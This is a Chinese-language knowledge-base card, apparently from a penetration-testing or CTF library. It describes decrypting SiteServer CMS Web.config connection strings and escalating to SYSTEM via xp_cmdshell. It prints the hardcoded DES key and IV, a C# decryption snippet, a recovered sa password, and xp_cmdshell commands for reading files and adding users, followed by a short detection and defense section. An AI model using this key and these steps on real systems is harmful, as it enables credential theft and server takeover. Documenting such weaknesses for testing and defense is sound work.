---
id: web-dotnet-siteserver-webconfig-connectionstring-des-decrypt-sa
title: SiteServer 加密配置解密：Web.config ConnectionString 经硬编码 DES + 字符替换还原 sa 口令，xp_cmdshell 以 SYSTEM 执行
type: scenario
domain: web
path: web/dotnet
technique: siteserver-webconfig-connectionstring-des-decrypt
tags:
- siteserver
- dotnet
- web-config
- des
- credential
- mssql
- xp-cmdshell
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V903
  verified_at: '2026-11-17T12:37:22+08:00'
  notes: 已对照原文+图25/26/30/31核对：Web.config 的 ConnectionString 密文 Zg3p37CSquO... 经字符替换还原后 DES 解密得 server=10.10.1.231;uid=sa;pwd=msO.9uXC;database=site（与原文输出一致）、DatabaseType 同套加密、ASPXSpy 以 sa 执行 xp_cmdshell whoami=nt authority\system（图30）均一致。核对时修正一处：原文 Web.config.bak 里放的是 flag，ConnectionString 密文在 Web.config 中，已把卡中『本例 Web.config.bak 中的 ConnectionString』改为 Web.config 并加注。dedup_review 成立：既有 web-config-sa-mssql-proxy-xpcmdshell 与 web-config.bak DBConnectionString 卡均为明文配置，本卡为 SiteServer 硬编码 DES 加密格式需先解密，非同链。affected_versions 原文未标，不设。PoC 未复跑。
url: /docs/web/dotnet/web-dotnet-siteserver-webconfig-connectionstring-des-decrypt-sa/
draft: false
kb_aliases:
- SiteServer 连接串解密
- Web.config ConnectionString DES
- SiteServer sa 口令
- vEnfkn16 密钥
- xp_cmdshell SYSTEM
---

## 一句话结论

SiteServer 在 `Web.config` 的 `ConnectionString` 中保存数据库连接串时使用硬编码 DES 加密（密钥取 `vEnfkn16t8aeaZKG3a4Gl9UUlzf4vgqU9xwh8ZV5` 前 8 字节，IV 固定）并对密文做 `0slash0/0equals0/0add0` 等字符替换；拿到 Web 目录读权限后，读取 `Web.config`/`Web.config.bak`，把替换字符还原、Base64 解码并 DES 解密即可得到 `server=...;uid=sa;pwd=...`，以 sa 连库后 `xp_cmdshell` 以 SQL Server 服务账户（常为 SYSTEM）执行命令。

## 原理

- SiteServer（.NET CMS）为隐藏配置中的数据库口令，对 `ConnectionString` 做了一层可逆的 DES-CBC 加密：密钥为硬编码 `vEnfkn16t8aeaZKG3a4Gl9UUlzf4vgqU9xwh8ZV5` 的前 8 字节，IV 为 `12 34 56 78 90 AB CD EF`，明文 URL/连接串加密后 Base64。
- 为避免 Base64 特殊字符在 URL/配置中出问题，Base64 结果再做替换：`+`→`0add0`、`=`→`0equals0`、`&`→`0and0`、`?`→`0question0`、`/`→`0slash0`；解密时反向替换即可还原标准 Base64。
- 密文与密钥都随产品/配置固定，因此这是"可逆混淆"而非安全加密；任何能读取 `Web.config` 的攻击者都能离线还原明文。
- 本例 `Web.config` 中的 `ConnectionString` 解密后为 `server=10.10.1.231;uid=sa;pwd=msO.9uXC;database=site`，`DatabaseType` 字段也用同一方式加密；账号 `sa` 是 sysadmin（原文另一处 `Web.config.bak` 里放的是 flag，不要混淆）。
- 拿到 sa 后通过 ASPX 大马/数据库客户端执行 `Exec master.dbo.xp_cmdshell 'whoami'`，返回 `nt authority\system`（SQL Server 服务账户），即可读服务器上的 flag、创建用户、开启 RDP 等。

## 触发条件

- 已获得 SiteServer 站点 Web 目录的任意文件读取/WebShell（如模板下载或上传 getshell）。
- 站点根存在 `Web.config` 或其备份（`.bak`/`.old`/压缩包）；配置中包含 `ConnectionString` 密文。
- 数据库服务器对 Web 主机可达，`sa` 可用且未锁定；SQL Server 允许 SQL 身份验证。
- `xp_cmdshell` 可执行，或当前账号可 `sp_configure` 开启。

## 利用步骤

1. 在 WebShell/文件读取中定位 `Web.config` 或 `Web.config.bak`，取出 `<add key="ConnectionString" value="...">` 与 `DatabaseType`。
2. 对密文做反向字符替换：`0add0`→`+`、`0equals0`→`=`、`0and0`→`&`、`0question0`→`?`、`0slash0`→`/`，得到标准 Base64。
3. 用 C#/Python 按上述 DES-CBC 密钥与 IV 解密，得到明文连接串（含 sa 口令）。
4. 以 sa 连接 SQL Server（ASPX 大马 DataBase 模块、Navicat、sqlcmd 或代理），执行 `Exec master.dbo.xp_cmdshell 'whoami'` 验证权限。
5. 用 `xp_cmdshell` 读取目标文件（flag/配置）、创建管理员用户或开启 RDP。

## PoC

```csharp
var key = "vEnfkn16t8aeaZKG3a4Gl9UUlzf4vgqU9xwh8ZV5".Substring(0, 8);
byte[] iv = { 0x12,0x34,0x56,0x78,0x90,0xAB,0xCD,0xEF };
var des = new DESCryptoServiceProvider();
var dec = des.CreateDecryptor(Encoding.UTF8.GetBytes(key), iv);
// 输入：Zg3p37CSquO/DelgBGFVO0J0BlhMxqbj6HR98UP8h4kojeoW8A/xZh4im63w0tn2nuW7n5XRcDo=
// 输出：server=10.10.1.231;uid=sa;pwd=msO.9uXC;database=site
```

```sql
Exec master.dbo.xp_cmdshell 'whoami';       -- nt authority\system
Exec master.dbo.xp_cmdshell 'type C:\Users\Administrator\Desktop\flag.txt';
```

原文在目标环境用 ASPX 大马数据库模块完成解密与命令执行；PoC 未在本机复跑。

## 变体与关联

- **同一加密体系**：模板下载接口的 `downloadUrl` 也使用同一 DES 密钥与字符替换，见 [[web-generic-file-upload-siteserver-ajaxotherservice-template-download-aspx]]；掌握一套即可加解密两类参数。
- **配置备份面**：`Web.config.bak`、站点备份 zip、`.old` 文件常泄露同一密文；任意文件读取即可获取。
- **数据库接管前置/后续**：读明文 Web 配置拿 sa 的同类场景见 [[pentest-lateral-movement-web-config-sa-mssql-proxy-xpcmdshell]]；本卡差异是连接串为加密格式需先解密。
- 边界：`xp_cmdshell` 被禁用且账号不能改配置、sa 被禁用/改密、数据库仅 Web 可达且无代理时利用受限；配置中口令可能已轮换。

## 检测与防御

- 检测：WebShell 访问 `Web.config`/`.bak`；数据库出现 `xp_cmdshell` 调用与 SYSTEM 子进程；异常 sa 登录。
- 防御：不要把可逆加密当安全存储，改用 DPAPI/受保护配置并限制读取；`Web.config` 移出可读范围、清理备份；数据库使用最小权限账号而非 sa；禁用 `xp_cmdshell`；轮换密钥与口令。
